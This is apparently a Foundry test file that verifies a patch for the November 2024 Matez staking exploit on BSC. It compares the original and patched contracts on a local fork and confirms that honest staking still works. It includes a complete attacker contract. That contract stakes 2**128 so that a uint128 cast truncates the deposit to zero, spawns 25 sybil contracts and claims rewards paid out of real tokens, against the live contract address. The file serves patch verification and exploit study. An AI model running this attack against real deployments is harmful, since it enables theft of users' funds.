// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the Matez staking exploit (BSC, Nov 2024).
//
// The fix (patch/fix.diff): MatezStakingProgram.stake() starts with
// require(amnt <= type(uint128).max, "Amount exceeds uint128"), so the uint128(amnt)
// cast that prices the deposit can no longer drop high bits. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/MatezStakingProgram.sol)
// compiled with the on-chain contract's exact compiler settings, immutables carried
// over; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-11-Matez_exp -vv

address constant MATEZ_STAKING_PROG = 0x326FB70eF9e70f8f4c38CFbfaF39F960A5C252fa;
address constant MATEZ_TOKEN = 0x010C0D77055A26D09bb474EF8d81975F55bd8Fc9;
address constant SPONSOR = 0x80d93e9451A6830e9A531f15CCa42Cb0357D511f;

struct UserInfo {
    uint256 id;
    address sponsor;
    uint40 directs;
    uint40 gen;
    uint256 selfInvest;
    uint256 directInvest;
    uint256 teamInvest;
    uint256 balance;
    uint40 invest_count;
    bool ldty_status;
    uint256 total_income;
    uint40 lastclaim;
}

interface IMatezStaking {
    function register(address _sponsor) external;
    function stake(uint256 amnt) external;
    function claim(uint40 typ, uint40 pkgid, uint256 amount) external;
    function token1() external view returns (address);
    function depositToken() external view returns (address);
    function estimateAmountOut(address tokenIn, uint128 amountIn, uint32 secondsAgo) external view returns (uint256);
    // The public getter returns the 12 static User fields; a struct of the same static
    // fields has the same ABI encoding.
    function users(address) external view returns (UserInfo memory);
}

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

IMatezStaking constant STAKING = IMatezStaking(MATEZ_STAKING_PROG);
IERC20Like constant MATEZ = IERC20Like(MATEZ_TOKEN);

/// The DeFiHackLabs attack from test/Matez_exp.sol (testExploit), moved into its own
/// contract so it can run against both versions.
contract MatezAttacker {
    function run() external {
        uint256 amount = 340282366920938463463374607431768211456; // 2**128 -> uint128(amount) == 0
        STAKING.register(SPONSOR);
        STAKING.stake(amount);
        for (uint256 i = 0; i < 25; i++) {
            new MatezSybil(address(this), amount);
        }
        STAKING.claim(uint40(3), uint40(1), 0);
    }
}

contract MatezSybil {
    constructor(address sponsor, uint256 amount) {
        STAKING.register(sponsor);
        STAKING.stake(amount);
    }
}

contract MatezPatchTest is Test {
    // The fork state already has code at this test contract's CREATE addresses (the
    // original PoC's deploys), so the attacker is deployed with CREATE2 (fixed salt).
    bytes32 constant ATTACKER_SALT = keccak256("matez-patch-attacker");
    string constant PATCHED_RUNTIME = "patch/runtime/0x326fb70ef9e70f8f4c38cfbfaf39f960a5c252fa.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 44_222_632 - 1);
        vm.label(MATEZ_STAKING_PROG, "MatezStakingProgram");
        vm.label(MATEZ_TOKEN, "MATEZ");
    }

    function _applyPatch() internal {
        vm.etch(MATEZ_STAKING_PROG, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the free stake inflates the accounting and the
    /// tier-1 achievement reward pays out real MATEZ.
    function test_vulnerable_freeStakeClaimsReward() public {
        uint256 stakingBefore = MATEZ.balanceOf(MATEZ_STAKING_PROG);
        MatezAttacker attacker = new MatezAttacker{salt: ATTACKER_SALT}();
        attacker.run();
        UserInfo memory u = STAKING.users(address(attacker));
        uint40 directs = u.directs;
        uint256 selfInvest = u.selfInvest;
        emit log_named_decimal_uint("vulnerable: attacker MATEZ", MATEZ.balanceOf(address(attacker)), 18);
        emit log_named_uint("vulnerable: attacker selfInvest", selfInvest);
        emit log_named_uint("vulnerable: attacker directs", directs);
        assertEq(selfInvest, 2 ** 128, "credited 2**128 for a 0-token transfer");
        assertGt(MATEZ.balanceOf(address(attacker)), 0, "reward paid out");
        assertEq(
            stakingBefore - MATEZ.balanceOf(MATEZ_STAKING_PROG),
            MATEZ.balanceOf(address(attacker)),
            "the reward came out of the staking contract"
        );
    }

    /// Same attack, patched code: stake(2**128) reverts, nothing is credited, no reward.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 stakingBefore = MATEZ.balanceOf(MATEZ_STAKING_PROG);
        MatezAttacker attacker = new MatezAttacker{salt: ATTACKER_SALT}();

        vm.expectRevert(bytes("Amount exceeds uint128"));
        attacker.run();

        UserInfo memory u = STAKING.users(address(attacker));
        uint256 id = u.id;
        uint256 selfInvest = u.selfInvest;
        emit log_named_decimal_uint("patched: attacker MATEZ", MATEZ.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: staking MATEZ before", stakingBefore, 18);
        emit log_named_decimal_uint("patched: staking MATEZ after", MATEZ.balanceOf(MATEZ_STAKING_PROG), 18);
        assertEq(MATEZ.balanceOf(address(attacker)), 0, "attacker got no MATEZ");
        assertEq(MATEZ.balanceOf(MATEZ_STAKING_PROG), stakingBefore, "staking contract keeps its MATEZ");
        assertEq(id, 0, "the whole attack transaction was rolled back");
        assertEq(selfInvest, 0, "no investment credited");
    }

    /// The patch keeps staking working: an honest 500-unit stake pulls the oracle quote
    /// for 500 units and credits exactly 500 units to the user and the sponsor.
    function test_patched_honestStakeStillWorks() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amnt = 500e18;
        uint256 quote = STAKING.estimateAmountOut(STAKING.token1(), uint128(amnt), 1);
        assertGt(quote, 0, "quote");
        assertEq(STAKING.depositToken(), MATEZ_TOKEN, "deposit token");

        deal(MATEZ_TOKEN, alice, quote);
        uint256 sponsorDirectBefore = STAKING.users(SPONSOR).directInvest;
        uint256 stakingBefore = MATEZ.balanceOf(MATEZ_STAKING_PROG);

        vm.startPrank(alice);
        STAKING.register(SPONSOR);
        MATEZ.approve(MATEZ_STAKING_PROG, type(uint256).max);
        STAKING.stake(amnt);
        vm.stopPrank();

        uint256 selfInvest = STAKING.users(alice).selfInvest;
        uint256 sponsorDirectAfter = STAKING.users(SPONSOR).directInvest;
        emit log_named_decimal_uint("patched: honest stake paid MATEZ", quote, 18);
        assertEq(MATEZ.balanceOf(alice), 0, "alice paid the quote");
        assertEq(MATEZ.balanceOf(MATEZ_STAKING_PROG), stakingBefore + quote, "staking received the quote");
        assertEq(selfInvest, amnt, "selfInvest credited 500 units");
        assertEq(sponsorDirectAfter - sponsorDirectBefore, amnt, "sponsor directInvest credited 500 units");

        // An honest user cannot be credited a truncated amount either: one above the bound reverts.
        vm.prank(alice);
        vm.expectRevert(bytes("Amount exceeds uint128"));
        STAKING.stake(uint256(type(uint128).max) + 1);
    }
}
